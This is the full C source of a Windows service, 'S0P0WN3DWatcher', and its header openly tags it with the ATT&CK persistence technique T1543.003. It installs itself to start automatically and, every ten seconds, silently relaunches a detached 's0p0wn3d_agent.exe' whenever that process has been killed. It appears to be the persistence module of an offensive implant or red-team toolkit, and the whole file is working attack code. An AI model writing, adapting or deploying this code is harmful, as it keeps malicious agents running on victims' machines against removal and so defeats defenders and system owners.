/*
 * watchdog.c -- Process Watchdog Service (M4)
 *
 * A lightweight Windows service that monitors the agent process
 * and restarts it automatically if it is killed.
 *
 * Usage:
 *   watchdog.exe install   -- install and start the service
 *   watchdog.exe uninstall -- stop and remove the service
 *   (no args)              -- run as a service (called by SCM)
 *
 * The watchdog looks for the agent executable in the same directory
 * as itself, named s0p0wn3d_agent.exe.
 *
 * ATT&CK: T1543.003 (Create or Modify System Process: Windows Service)
 */

#define _WIN32_WINNT 0x0601
#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>
#include <string.h>

#define SERVICE_NAME        "S0P0WN3DWatcher"
#define AGENT_EXE_NAME      "s0p0wn3d_agent.exe"
#define CHECK_INTERVAL_MS   10000

static SERVICE_STATUS        g_status;
static SERVICE_STATUS_HANDLE g_status_handle;
static HANDLE                g_stop_event = NULL;

static void set_service_status(DWORD state, DWORD exit_code, DWORD wait_hint)
{
    static DWORD checkpoint = 1;
    g_status.dwCurrentState  = state;
    g_status.dwWin32ExitCode = exit_code;
    g_status.dwWaitHint      = wait_hint;
    g_status.dwCheckPoint    = (state == SERVICE_RUNNING || state == SERVICE_STOPPED)
                               ? 0 : checkpoint++;
    SetServiceStatus(g_status_handle, &g_status);
}

static void get_agent_path(char *out, size_t out_size)
{
    char self[MAX_PATH];
    GetModuleFileNameA(NULL, self, MAX_PATH);
    char *slash = strrchr(self, '\\');
    if (slash) {
        *(slash + 1) = '\0';
        snprintf(out, out_size, "%s%s", self, AGENT_EXE_NAME);
    } else {
        snprintf(out, out_size, "%s", AGENT_EXE_NAME);
    }
}

static DWORD find_process(const char *exe_name)
{
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;

    PROCESSENTRY32 pe;
    pe.dwSize = sizeof(pe);
    DWORD pid = 0;

    if (Process32First(snap, &pe)) {
        do {
            if (_stricmp(pe.szExeFile, exe_name) == 0) {
                pid = pe.th32ProcessID;
                break;
            }
        } while (Process32Next(snap, &pe));
    }
    CloseHandle(snap);
    return pid;
}

static int start_agent(const char *agent_path)
{
    STARTUPINFOW si;
    PROCESS_INFORMATION pi;
    memset(&si, 0, sizeof(si));
    si.cb = sizeof(si);
    memset(&pi, 0, sizeof(pi));

    wchar_t wpath[MAX_PATH];
    MultiByteToWideChar(CP_ACP, 0, agent_path, -1, wpath, MAX_PATH);

    if (!CreateProcessW(NULL, wpath, NULL, NULL, FALSE,
                        CREATE_NO_WINDOW | DETACHED_PROCESS,
                        NULL, NULL, &si, &pi))
        return -1;

    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    return 0;
}

static VOID WINAPI service_ctrl_handler(DWORD ctrl)
{
    if (ctrl == SERVICE_CONTROL_STOP) {
        set_service_status(SERVICE_STOP_PENDING, NO_ERROR, 3000);
        SetEvent(g_stop_event);
    }
}

static VOID WINAPI service_main(DWORD argc, LPSTR *argv)
{
    (void)argc; (void)argv;

    g_status_handle = RegisterServiceCtrlHandlerA(SERVICE_NAME, service_ctrl_handler);
    if (!g_status_handle) return;

    g_status.dwServiceType      = SERVICE_WIN32_OWN_PROCESS;
    g_status.dwControlsAccepted = SERVICE_ACCEPT_STOP;
    set_service_status(SERVICE_START_PENDING, NO_ERROR, 3000);

    g_stop_event = CreateEvent(NULL, TRUE, FALSE, NULL);
    if (!g_stop_event) {
        set_service_status(SERVICE_STOPPED, GetLastError(), 0);
        return;
    }

    char agent_path[MAX_PATH];
    get_agent_path(agent_path, sizeof(agent_path));

    set_service_status(SERVICE_RUNNING, NO_ERROR, 0);

    while (WaitForSingleObject(g_stop_event, CHECK_INTERVAL_MS) == WAIT_TIMEOUT) {
        DWORD pid = find_process(AGENT_EXE_NAME);
        if (pid == 0) {
            start_agent(agent_path);
        }
    }

    set_service_status(SERVICE_STOPPED, NO_ERROR, 0);
}

static int cmd_install(void)
{
    char self[MAX_PATH];
    GetModuleFileNameA(NULL, self, MAX_PATH);

    SC_HANDLE scm = OpenSCManager(NULL, NULL, SC_MANAGER_CREATE_SERVICE);
    if (!scm) {
        fprintf(stderr, "[watchdog] OpenSCManager failed: %lu\n", GetLastError());
        return -1;
    }

    SC_HANDLE svc = CreateServiceA(
        scm, SERVICE_NAME, SERVICE_NAME,
        SERVICE_ALL_ACCESS,
        SERVICE_WIN32_OWN_PROCESS,
        SERVICE_AUTO_START,
        SERVICE_ERROR_NORMAL,
        self,
        NULL, NULL, NULL, NULL, NULL);

    if (!svc) {
        DWORD err = GetLastError();
        if (err == ERROR_SERVICE_EXISTS) {
            svc = OpenServiceA(scm, SERVICE_NAME, SERVICE_ALL_ACCESS);
            if (!svc) {
                CloseServiceHandle(scm);
                return -1;
            }
        } else {
            fprintf(stderr, "[watchdog] CreateService failed: %lu\n", err);
            CloseServiceHandle(scm);
            return -1;
        }
    }

    StartServiceA(svc, 0, NULL);
    printf("[watchdog] service installed and started: %s\n", SERVICE_NAME);

    CloseServiceHandle(svc);
    CloseServiceHandle(scm);
    return 0;
}

static int cmd_uninstall(void)
{
    SC_HANDLE scm = OpenSCManager(NULL, NULL, SC_MANAGER_ALL_ACCESS);
    if (!scm) return -1;

    SC_HANDLE svc = OpenServiceA(scm, SERVICE_NAME, SERVICE_ALL_ACCESS);
    if (!svc) {
        CloseServiceHandle(scm);
        return -1;
    }

    SERVICE_STATUS status;
    ControlService(svc, SERVICE_CONTROL_STOP, &status);
    Sleep(1000);
    DeleteService(svc);
    printf("[watchdog] service removed: %s\n", SERVICE_NAME);

    CloseServiceHandle(svc);
    CloseServiceHandle(scm);
    return 0;
}

int main(int argc, char *argv[])
{
    if (argc > 1) {
        if (strcmp(argv[1], "install") == 0)
            return cmd_install();
        if (strcmp(argv[1], "uninstall") == 0)
            return cmd_uninstall();
        fprintf(stderr, "Usage: %s [install|uninstall]\n", argv[0]);
        return 1;
    }

    SERVICE_TABLE_ENTRYA table[] = {
        { (LPSTR)SERVICE_NAME, service_main },
        { NULL, NULL }
    };

    if (!StartServiceCtrlDispatcherA(table)) {
        fprintf(stderr, "[watchdog] not running as a service, use 'install' or 'uninstall'\n");
        return 1;
    }
    return 0;
}
